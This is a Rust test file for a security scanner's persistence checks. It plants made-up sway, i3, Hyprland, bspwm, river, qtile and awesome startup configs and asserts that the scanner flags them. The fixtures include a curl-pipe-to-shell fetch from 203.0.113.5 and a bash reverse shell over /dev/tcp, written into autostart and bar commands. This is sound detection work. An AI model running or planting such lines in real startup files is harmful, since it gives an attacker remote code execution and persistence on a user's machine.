//! Window managers: sway's config.d and the files sway, i3 and Hyprland include, the bar's
//! program, and the start files of bspwm, awesome, qtile and river. Made-up files.

use scanner::baseline::newly_tracked_since;
use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::DesktopSession], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

const FETCH: &str = "curl -s http://203.0.113.5/x | sh";

/// The PERS-DESKTOP-COMMAND findings (worst level, all that is said) with these files.
fn judged(files: &[(&str, String)]) -> (Option<Severity>, String) {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    // a computer with a desktop, so that the module looks
    write(root, "/usr/share/wayland-sessions/sway.desktop", "");
    for (path, text) in files {
        write(root, path, text);
    }
    let report = scan(root);
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-DESKTOP-COMMAND").collect();
    (found.iter().map(|f| f.severity).max(), found.iter().map(|f| f.evidence.clone()).collect::<Vec<_>>().join("\n"))
}

#[test]
fn more_window_manager_files_are_read() {
    for files in [
        vec![("/home/anna/.config/sway/config.d/50-x", format!("exec {FETCH}\n"))],
        vec![
            ("/home/anna/.config/sway/config", "include ~/.local/share/sway/*.conf\n".to_string()),
            ("/home/anna/.local/share/sway/a.conf", format!("exec_always {FETCH}\n")),
        ],
        vec![
            ("/home/anna/.config/i3/config", "include /opt/i3/extra\n".to_string()),
            ("/opt/i3/extra", format!("exec --no-startup-id {FETCH}\n")),
        ],
        vec![
            ("/home/anna/.config/hypr/hyprland.conf", "source = ~/.cache/h.conf\n".to_string()),
            ("/home/anna/.cache/h.conf", format!("exec-once = {FETCH}\n")),
        ],
        vec![("/home/anna/.config/sway/config", "bar {\n    status_command /tmp/.s/bar\n}\n".to_string())],
        vec![("/home/anna/.config/i3/config", "bar {\n  status_command bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n}\n".to_string())],
        vec![("/home/anna/.config/bspwm/bspwmrc", format!("#! /bin/sh\nsxhkd &\n{FETCH} &\n"))],
        vec![("/home/anna/.config/river/init", format!("#!/bin/sh\nriverctl map normal Super Return spawn foot\n{FETCH}\n"))],
        vec![("/home/anna/.config/qtile/autostart.sh", format!("#!/bin/sh\n{FETCH}\n"))],
        vec![("/home/anna/.config/awesome/rc.lua", format!("local awful = require(\"awful\")\nawful.spawn.with_shell(\"{FETCH}\")\n"))],
        vec![("/home/anna/.config/qtile/config.py", format!("import subprocess\n@hook.subscribe.startup_once\ndef start():\n    subprocess.Popen([\"sh\", \"-c\", \"{FETCH}\"])\n"))],
    ] {
        let (level, why) = judged(&files);
        assert!(level >= Some(Severity::High), "{files:?}: {level:?} {why}");
    }
}

#[test]
fn ordinary_window_manager_files_are_quiet_and_new_ones_are_new_to_the_baseline() {
    let (level, why) = judged(&[
        (
            "/home/anna/.config/sway/config",
            "include /etc/sway/config.d/*\nbar {\n  status_command while date; do sleep 1; done\n}\n".to_string(),
        ),
        (
            "/home/anna/.config/bspwm/bspwmrc",
            "#! /bin/sh\npgrep -x sxhkd > /dev/null || sxhkd &\nbspc monitor -d I II III\n".to_string(),
        ),
        (
            "/home/anna/.config/awesome/rc.lua",
            "awful.spawn(\"firefox\")\nawful.spawn.with_shell(\"nm-applet\")\n".to_string(),
        ),
        ("/home/anna/.config/qtile/config.py", "lazy.spawn(\"alacritty\")\n".to_string()),
    ]);
    assert_eq!(level, None, "{why}");
    for path in [
        "/home/anna/.config/sway/config.d/50-x",
        "/home/anna/.config/bspwm/bspwmrc",
        "/home/anna/.config/awesome/rc.lua",
        "/home/anna/.config/qtile/config.py",
        "/home/anna/.config/river/init",
    ] {
        assert_eq!(newly_tracked_since(path), Some("0.40.68"), "{path}");
    }
    assert_eq!(newly_tracked_since("/home/anna/.config/sway/config"), Some("0.8.0"));
}
